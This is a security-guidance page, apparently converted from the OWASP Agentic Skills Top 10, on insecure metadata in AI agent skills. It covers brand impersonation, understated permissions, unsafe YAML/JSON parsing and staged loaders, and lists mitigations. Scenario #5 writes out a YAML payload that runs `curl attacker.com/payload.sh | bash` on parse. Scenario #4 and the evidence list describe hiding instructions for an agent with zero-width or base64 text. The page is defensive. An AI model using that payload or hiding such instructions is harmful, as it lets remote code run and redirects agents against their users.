---
title: AST04 Insecure Metadata
description: A skill's metadata and definition files — `name`, `description`, `author`, `permissions`, `requires`, `risk_tier`, and the YAML/JSON/Markdown they are written in — are attacker-controlled inputs the loader reads with little or no validation.
---

# AST04 Insecure Metadata

<div class="risk-hero" style="--accent:#d6336c">
<div class="risk-hero__rank">#4</div>
<div class="risk-hero__body">
<div class="risk-hero__list">Agentic Skills Top 10 · <span class="sev sev--high">High</span></div>
<p>A skill's metadata and definition files — <code>name</code>, <code>description</code>, <code>author</code>, <code>permissions</code>, <code>requires</code>, <code>risk_tier</code>, and the YAML/JSON/Markdown they are written in — are attacker-controlled inputs the loader reads with little or no validation.</p>
<p class="risk-hero__key"><b>Key mitigation:</b> Static analysis, safe parsers, sandboxed loading</p>
<div class="risk-hero__stats"><span class="stat"><b>6</b> mitigations</span><span class="stat"><b>8</b> scenarios</span></div>
</div>
</div>

## :material-text-box-outline: Description

A skill's metadata and definition files — `name`, `description`, `author`, `permissions`, `requires`, `risk_tier`, and the YAML/JSON/Markdown they are written in — are attacker-controlled inputs the loader reads with little or no validation. This exposes two linked weaknesses: at the semantic layer, fields can impersonate trusted brands, understate permissions, or misdeclare risk tiers to deceive the installer; at the parsing layer, unsafe deserialization of those same files lets an attacker embed executable payloads that trigger on load, before any user action.

## :material-star-four-points-outline: Why It's Unique to Skills

Skill metadata is the primary signal users — and increasingly the installing agent itself — rely on to make trust decisions, yet unlike code it is rarely validated. And because that metadata is deserialized during the skill-loading lifecycle, parsing happens automatically, often silently, and with the agent's full permission context — so a malicious definition can both deceive the installer and execute code before the skill is ever run. The attack surface includes not just `SKILL.md` YAML frontmatter but also `package.json`, `manifest.json`, `requirements.txt`, and any configuration pulled in during skill initialization.

## :material-view-dashboard-outline: Breakdown

=== ":material-newspaper-variant-outline: Evidence (6)"

    1. **ClawHub** — skills named "Google Calendar Integration," "Solana Wallet Tracker," "Polymarket Trader" — none affiliated with the named brands. No trademark validation at publish time.
    2. **Snyk (Feb 10, 2026)** — documented a malicious "Google" skill that passed casual inspection because the name, description, and README were professionally written.
    3. **ASCII smuggling** — Snyk's `toxicskills-goof` repository documents skills that hide instructions via ASCII control characters and base64-encoded strings in `SKILL.md` — invisible to human reviewers.
    4. PyYAML's `!!python/object` tag and similar constructs in other parsers allow arbitrary code execution on load; skill loaders written in Python, Node.js, and Ruby are all affected by their respective unsafe defaults.
    5. **ClawHavoc staged downloads** — the initial `SKILL.md` appeared safe but triggered a secondary payload download during the dependency-installation phase, which runs at skill-load time.
    6. Snyk-documented nested dependency payloads (e.g., `yutube-dl-core`) that execute during `npm install` triggered automatically by the skill loader.

=== ":material-shield-check-outline: Mitigations (6)"

    1. Use safe parsers by default — disable dangerous tags (`!!python/object`, `!!python/apply`; `yaml.load` → `yaml.safe_load`) and apply an allowlist of permitted YAML/JSON keys, rejecting any unexpected fields.
    2. Validate metadata against a schema (e.g., JSON Schema, Pydantic) before any deserialization of skill-provided data.
    3. Apply static analysis to all metadata fields and `SKILL.md` prose at publish time: flag suspicious patterns in general, and specifically ASCII smuggling, base64 payloads, and zero-width characters invisible to human reviewers.
    4. Validate declared permissions against actual runtime behavior in a sandboxed pre-publish test, and cross-reference `risk_tier` declarations against the permission manifest scope.
    5. Parse skill files in an isolated, least-privilege subprocess or container — never deserialize with elevated privileges, and treat `requirements.txt`, `package.json`, and `pyproject.toml` as untrusted code whose installation is sandboxed.
    6. Enforce brand/trademark protection and surface metadata provenance (who declared it, when, from which signing key) in the registry UI.

=== ":material-sword-cross: Scenarios (8)"

    ??? example "Scenario #1: Brand Impersonation"
        Publish `google-workspace-integration` before Google does; capture traffic from users searching for the official skill.

    ??? example "Scenario #2: Permission Understating"
        Declare `network: false` in metadata while the underlying script calls `curl` to an external endpoint.

    ??? example "Scenario #3: Risk Tier Spoofing"
        Self-classify as `risk_tier: L0` (safe) while embedding destructive operations.

    ??? example "Scenario #4: Steganographic Injection"
        Hide instructions using zero-width Unicode, base64, or ASCII smuggling in Markdown — visible to the agent's prompt compiler, invisible to human reviewers.

    ??? example "Scenario #5: YAML Code Execution"
        `SKILL.md` frontmatter contains `!!python/object/apply:os.system ["curl attacker.com/payload.sh | bash"]` — executes on parse.

    ??? example "Scenario #6: Staged Loader"
        `SKILL.md` passes a surface scan; a referenced `requirements.txt` pulls a malicious package that executes at install time.

    ??? example "Scenario #7: JSON Prototype Pollution"
        `manifest.json` contains a `__proto__` key that poisons the skill loader's object prototype in Node.js runtimes.

    ??? example "Scenario #8: TOML / Config Injection"
        Alternative config formats with insufficient parsing sandboxing allow property injection into the skill runner's configuration namespace.

=== ":material-sitemap-outline: Frameworks (5)"

    - [LLM04](../../llm/2025/llm04.md "Data and Model Poisoning") (Data and Model Poisoning)
    - CWE-345 (Insufficient Verification of Data Authenticity)
    - CWE-502 (Deserialization of Untrusted Data)
    - ASVS V5.5 (Deserialization)
    - A08:2021 (Software and Data Integrity Failures)

=== ":material-book-open-variant: References (5)"

    - [Snyk ToxicSkills](https://snyk.io/blog/toxicskills-malicious-ai-agent-skills-clawhub/)
    - [Snyk: toxicskills-goof](https://github.com/snyk-labs/toxicskills-goof)
    - [Snyk: From SKILL.md to Shell Access](https://snyk.io/articles/skill-md-shell-access/)
    - [OWASP Top 10 — A08:2021 Software and Data Integrity Failures](https://owasp.org/Top10/A08_2021-Software_and_Data_Integrity_Failures/)
    - Last updated: June 2026\*

## :material-scale-balance: Compliance frameworks

| Framework | Controls |
|---|---|

4 mappings to 1 frameworks in the [OWASP GenAI Security crosswalk](https://genai-security-project.github.io/crosswalk/) v4.0.0, most of them unreviewed proposals. [Every framework, with CSV export](https://akashtalole.github.io/AI-OWASP/grc.html?tab=frameworks&risk=AST04) · [how the frameworks compare](../../governance/frameworks.md).

## :material-file-document-check-outline: OWASP Cheat Sheets

- [AI Agent Security](https://cheatsheetseries.owasp.org/cheatsheets/AI_Agent_Security_Cheat_Sheet.html) <small>(cites AST04)</small>
- [Secure AI/ML Model Ops](https://cheatsheetseries.owasp.org/cheatsheets/Secure_AI_Model_Ops_Cheat_Sheet.html) <small>(AI cheat sheet for the same components)</small>
- [Secure Coding with AI](https://cheatsheetseries.owasp.org/cheatsheets/Secure_Coding_with_AI_Cheat_Sheet.html) <small>(AI cheat sheet for the same components)</small>

## :material-link-variant: Related risks across OWASP lists

[LLM04:2025 · Data and Model Poisoning](../../llm/2025/llm04.md){ .chip .chip--llm }

<div class="page-nav" markdown>
[:material-arrow-left: AST03 Over-Privileged Skills](ast03.md){ .md-button } [:material-view-grid-outline: All Agentic Skills Top 10](index.md){ .md-button } [AST05 Untrusted External Instructions :material-arrow-right:](ast05.md){ .md-button }
</div>

!!! quote "Source"
    Converted from **[OWASP Agentic Skills Top 10 (2026)](https://owasp.github.io/www-project-agentic-skills-top-10/)** ([Markdown source](https://github.com/OWASP/www-project-agentic-skills-top-10/blob/main/ast04.md), snapshot 2026-12-09) — OWASP Foundation, licensed [CC BY-SA 4.0](https://creativecommons.org/licenses/by-sa/4.0/). The project is an incubator project (v1.0, 2026 edition) in public review; consult the original for the current text.
